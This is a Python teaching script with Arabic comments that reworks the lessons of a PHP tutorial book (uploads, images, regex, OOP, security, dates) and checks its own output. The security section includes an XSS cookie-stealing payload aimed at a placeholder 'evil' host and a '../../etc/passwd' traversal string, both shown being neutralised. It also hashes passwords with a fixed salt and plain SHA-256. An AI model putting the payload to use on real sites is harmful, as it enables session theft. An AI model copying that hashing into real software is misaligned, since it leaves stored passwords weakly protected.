# -*- coding: utf-8 -*-
"""
العرض التنفيذي لدرس «تعلّم البرمجة بلغة PHP» — أبو السعود وايمش (GNU FDL).
لا يوجد مفسّر PHP في هذه البيئة (php -v: command not found)، لذا هذا
العرض ترجمة موثّقة لمفاهيم الكتاب الأساسية إلى بايثون قياسي (stdlib فقط)
مع الإبقاء على أسماء دوال PHP وثوابتها حيث أمكن، وشرح كل ترجمة في تعليق.
كل قسم يطبع نتيجته، وينتهي البرنامج بالخروج 0 عند نجاح كل الفحوصات.
"""
import hashlib
import html
import json
import os
import re
import time
from abc import ABC, abstractmethod
from datetime import datetime, timezone

CHECKS = []


def check(name, ok):
    CHECKS.append((name, bool(ok)))
    print(f"[{'OK' if ok else 'FAIL'}] {name}")


# ------------------------------------------------------------------
# 1) رفع الملفات — $_FILES وأكواد الخطأ (الفصل 11)
# ------------------------------------------------------------------
# PHP: $_FILES['file1']['name'|'size'|'type'|'tmp_name'|'error']
UPLOAD_ERR = {0: "UPLOAD_ERR_OK", 1: "UPLOAD_ERR_INI_SIZE",
              2: "UPLOAD_ERR_FORM_SIZE", 3: "UPLOAD_ERR_PARTIAL",
              4: "UPLOAD_ERR_NO_FILE", 6: "UPLOAD_ERR_NO_TMP_DIR",
              7: "UPLOAD_ERR_CANT_WRITE", 8: "UPLOAD_ERR_EXTENSION"}

ALLOWED_EXT = {"png", "jpg", "jpeg", "gif"}


def php_upload_status(name, size, error):
    """مكافئ لـ switch ($_FILES['file1']['error']) + فحص الامتداد في الكتاب."""
    if error != 0:
        return f"خطأ الرفع: {UPLOAD_ERR.get(error, 'UNKNOWN')} ({error})"
    ext = name.rsplit(".", 1)[-1].lower() if "." in name else ""
    if ext not in ALLOWED_EXT:
        return "مرفوض: الامتداد غير مسموح (تحقق من الامتداد لا من MIME type)"
    return f"مقبول: {name} ({size // 1024} KB)"


def upload_progress(bytes_processed, content_length):
    """مكافئ لـ round(bytes_processed / content_length * 100) في php_progress.php."""
    if content_length <= 0:
        return 0
    return round(bytes_processed / content_length * 100)


print("== 1) رفع الملفات ==")
print(php_upload_status("photo.png", 204800, 0))
print(php_upload_status("script.exe", 1024, 0))
print(php_upload_status("half.jpg", 51200, 3))
print("تقدم الرفع:", upload_progress(247534688, 705999396), "%")
check("رفع: png مقبول و exe مرفوض وجزئي مبلَّغ عنه",
      php_upload_status("photo.png", 1, 0).startswith("مقبول")
      and "مرفوض" in php_upload_status("script.exe", 1, 0)
      and "PARTIAL" in php_upload_status("x.jpg", 1, 3))
check("تقدّم الرفع 35% تقريبًا", upload_progress(247534688, 705999396) == 35)


# ------------------------------------------------------------------
# 2) الصور GD — بكسلات ومصفوفة صغيرة (الفصل 12)
#    imagecreatetruecolor / imagecolorallocate / imagefill /
#    imagecolorat / imagesetpixel / imagecopy / imagefilter
# ------------------------------------------------------------------
def make_image(w, h, color=(255, 255, 255)):
    """مكافئ لـ imagecreatetruecolor + imagefill: صورة = قائمة صفوف من RGB."""
    return [[color for _ in range(w)] for _ in range(h)]


def set_pixel(img, x, y, color):
    img[y][x] = color  # imagesetpixel($image, $x, $y, $color)


def get_pixel(img, x, y):
    return img[y][x]  # imagecolorat($image, $x, $y)


def flip_vertical(img):
    """قلب رأسي كما في دالة imagefilphorizontal بالكتاب: y -> height - y."""
    h = len(img)
    return [[img[h - 1 - y][x] for x in range(len(img[0]))] for y in range(h)]


def flip_horizontal(img):
    """قلب أفقي: x -> width - x."""
    return [list(reversed(row)) for row in img]


def grayscale(img):
    """مكافئ لـ imagefilter($image, IMG_FILTER_GRAYSCALE)."""
    return [[(sum(px) // 3,) * 3 for px in row] for row in img]


def thumbnail_size(w, h, max_w, max_h):
    """تصغير بلا تشويه كما في دالة resize الثالثة: نسبة واحدة للبعدين."""
    ratio = max(w / max_w, h / max_h)
    return (round(w / ratio), round(h / ratio))


def mirror_effect(img):
    """تأثير الانعكاس: قلب + تدرج شفافية، والناتج ضعف الارتفاع."""
    flipped = flip_vertical(img)
    h = len(img)
    faded = []
    for y, row in enumerate(flipped):
        alpha = 40 + (127 - 40) * (h - y) // h  # تدرج من 40 إلى 127
        faded.append([tuple(max(0, c - alpha) for c in px) for px in row])
    return img + faded  # imagecopymerge الأصل + المعكوس


print("\n== 2) صور GD ==")
img = make_image(4, 3, (0, 0, 0))
set_pixel(img, 0, 0, (255, 0, 0))
set_pixel(img, 3, 2, (0, 255, 0))
print("بكسل (0,0):", get_pixel(img, 0, 0), "| بكسل (3,2):", get_pixel(img, 3, 2))
print("قلب رأسي للصف الأول:", flip_vertical(img)[0])
print("رمادي للبكسل الأحمر:", grayscale(img)[0][0])
print("مصغّرة 1600x768 إلى 320x240:", thumbnail_size(1600, 768, 320, 240))
mir = mirror_effect(img)
print("انعكاس: الارتفاع", len(img), "->", len(mir))
check("البكسلات والقلب والرمادي", get_pixel(img, 0, 0) == (255, 0, 0)
      and flip_horizontal(img)[2][0] == (0, 255, 0)
      and grayscale(img)[0][0] == (85, 85, 85))
check("المصغّرة بلا تشويه 320x154", thumbnail_size(1600, 768, 320, 240) == (320, 154))
check("الانعكاس يضاعف الارتفاع", len(mir) == 2 * len(img))


# ------------------------------------------------------------------
# 3) التعابير النظامية و JSON والسلاسل (الفصول 5 و 6)
# ------------------------------------------------------------------
EMAIL_RE = re.compile(r"^([a-zA-Z0-9_])+@([a-zA-Z0-9_])+(\.[a-zA-Z0-9_]+)+$")
DATE_RE = re.compile(r"^\d{4}-\d{2}-\d{2}$")  # نمط YYYY-MM-DD من الكتاب

print("\n== 3) تعابير نظامية و JSON ==")
print("بريد صحيح؟", bool(EMAIL_RE.match("user@example.com")))
print("بريد خاطئ؟", bool(EMAIL_RE.match("user@@example")))
print("تاريخ صحيح؟", bool(DATE_RE.match("2013-03-01")))
# json_encode / json_decode مع true للمصفوفة الترابطية
users = {"user1": {"pass": "123", "email": "user1@example.com"}}
blob = json.dumps(users, ensure_ascii=False)
loaded = json.loads(blob)
print("JSON:", blob)
check("التعابير النظامية", bool(EMAIL_RE.match("user@example.com"))
      and not EMAIL_RE.match("user@@example")
      and bool(DATE_RE.match("2013-03-01")))
check("JSON ذهاب وعودة", loaded["user1"]["email"] == "user1@example.com")
# str_replace مقابل preg_replace (الفصل 13): البديل البسيط أسرع
s = "wot are you doin , let's repacel some mistakes"
t0 = time.perf_counter()
for _ in range(2000):
    a = s.replace("wot", "what").replace("doin", "doing").replace("repacel", "replace")
t1 = time.perf_counter()
for _ in range(2000):
    b = re.sub(r"wot|doin|repacel",
               lambda m: {"wot": "what", "doin": "doing", "repacel": "replace"}[m.group(0)], s)
t2 = time.perf_counter()
print("str_replace:", a)
print(f"زمن الاستبدال البسيط {t1 - t0:.4f}s مقابل regex {t2 - t1:.4f}s")
check("الاستبدال البسيط يعطي نفس النتيجة", a == b == "what are you doing , let's replace some mistakes")


# ------------------------------------------------------------------
# 4) البرمجة غرضية التوجه + النمط المفرد (الفصلان 14 و 15)
#    class / public / private / extends / abstract / final / trait
#    والـ Singleton مع اتصال واحد بقاعدة البيانات
# ------------------------------------------------------------------
class MySQL(ABC):
    """مكافئ لفئة mySQL في الفصل 15: نمط مفرد + اتصال واحد مشترك."""
    _instances = {}
    _connection = None

    def __new__(cls):
        if cls not in cls._instances:  # if(!self::$classObj) self::$classObj = new self();
            cls._instances[cls] = super().__new__(cls)
        return cls._instances[cls]

    def __init__(self):
        self._db = {"Host": "localhost", "UserName": "root",
                    "UserPass": "", "Name": "db"}

    def get_connection(self):
        if self._connection is None:
            self._connection = {"connected": True, **self._db}  # new mysqli(...)
        return self._connection

    def make_query(self, query):
        conn = self.get_connection()
        if not conn["connected"]:
            raise RuntimeError("خطأ اتصال")
        return f"نُفّذ على {conn['Name']}: {query}"


class MyLogin(MySQL):
    """ترث mySQL؛ تحميل زائد لـ getObj في كل فئة وارثة (الفصل 15)."""

    def login(self, user, password):
        # تنقية كما في الكتاب: preg_replace('/[^A-Za-z0-9]/','',$user)
        user = re.sub(r"[^A-Za-z0-9]", "", user or "")
        password = re.sub(r"[^A-Za-z0-9]", "", password or "")
        if not user or not password:
            return False
        return user == "user1" and password == "123"


class MySession(MyLogin):
    """سلسلة الوراثة mySQL <- myLogin <- mySession مع جلسة (الفصل 15)."""

    def __init__(self):
        super().__init__()
        self.session = {}  # $_SESSION

    def s_login(self, user, password):
        if self.login(user, password):
            self.session["username"] = user
            self.session["password"] = password
            return True
        return False

    def s_logout(self):
        self.session.pop("username", None)
        self.session.pop("password", None)

    def check_s_login(self):
        return (self.session.get("username") is not None
                and self.login(self.session.get("username"),
                               self.session.get("password")))


print("\n== 4) OOP + Singleton ==")
db1, db2 = MySQL(), MySQL()
print("نفس الكائن؟", db1 is db2, "| نفس الاتصال؟",
      db1.get_connection() is db2.get_connection())
print(db1.make_query("SELECT * FROM users"))
sess = MySession()
print("دخول:", sess.s_login("user1", "123"), "| تحقق الجلسة:",
      sess.check_s_login())
sess.s_logout()
print("بعد الخروج، تحقق الجلسة:", sess.check_s_login())
check("النمط المفرد: كائن واتصال واحد", db1 is db2
      and db1.get_connection() is db2.get_connection())
check("سلسلة الدخول والجلسة", sess.login("user1", "123")
      and not sess.login("user1", "wrong")
      and not sess.check_s_login())


# ------------------------------------------------------------------
# 5) الأمان (الفصل 16) — تنقية المدخلات وتشفير كلمات المرور
# ------------------------------------------------------------------
print("\n== 5) الأمان ==")
# htmlspecialchars: تحويل الوسوم إلى كيانات ضد XSS
xss = '<script>document.location="http://evil/?c="+document.cookie</script>'
safe = html.escape(xss, quote=True)
print("بعد htmlspecialchars:", safe)
# basename ضد تضمين الملفات ../../etc/passwd
evil_path = "../../etc/passwd"
print("basename:", os.path.basename(evil_path))
# كلمات المرور: الكتاب يستخدم md5/sha1 + salt (2013)؛ اليوم نستخدم
# خوارزمية أقوى — المبدأ نفسه: تجزئة أحادية الاتجاه + ملح عشوائي.
salt = "A@$!#dsadsf234r5dfsA"  # الملح من مثال الكتاب نفسه
stored = hashlib.sha256((salt + "secret123" + salt).encode()).hexdigest()
print("تجزئة كلمة المرور (sha256 + salt):", stored[:32], "...")
check("XSS محيّد و basename يمنع صعود المسار",
      "<script>" not in safe and os.path.basename(evil_path) == "passwd")
check("التجزئة حتمية أحادية الاتجاه",
      hashlib.sha256((salt + "secret123" + salt).encode()).hexdigest() == stored
      and stored != "secret123")


# ------------------------------------------------------------------
# 6) التاريخ والوقت (الفصل 8) + معايير الكود (الفصل 13)
# ------------------------------------------------------------------
print("\n== 6) التاريخ ومعايير الكود ==")
now = datetime.now(timezone.utc)
print("الآن (UTC):", now.strftime("%Y-%m-%d %H:%M:%S"))
print("طابع زمني:", int(now.timestamp()))
# getElapsedTime: «منذ ...» — فرق بالثواني ثم أكبر وحدة مناسبة
born = datetime(2013, 3, 1, tzinfo=timezone.utc)
delta = int((now - born).total_seconds())
years = delta // 31536000
print(f"منذ 2013-03-01 مضى نحو {years} سنة ({delta} ثانية)")
# طول السطر 80 حرفًا كحد أقصى (الفصل 13)
long_line = 'imagecopyresampled($tmp_image, $image, 0, 0, 0, 0, imagesx($image) * $percent / 100, imagesy($image) * $percent / 100, imagesx($image), imagesy($image));'
print("طول السطر الطويل:", len(long_line), "حرفًا — يتجاوز 80 فيجب تقسيمه")
check("طول السطر الطويل يتجاوز 80", len(long_line) > 80)
check("الطابع الزمني موجب بعد 1970", int(now.timestamp()) > 0)


# ------------------------------------------------------------------
# الخلاصة
# ------------------------------------------------------------------
print("\n== النتيجة ==")
failed = [n for n, ok in CHECKS if not ok]
print(f"الفحوصات: {len(CHECKS) - len(failed)}/{len(CHECKS)} ناجحة")
if failed:
    print("فاشلة:", failed)
    raise SystemExit(1)
print("كل مفاهيم الكتاب الأساسية نُفّذت وتحققّت — exit 0")
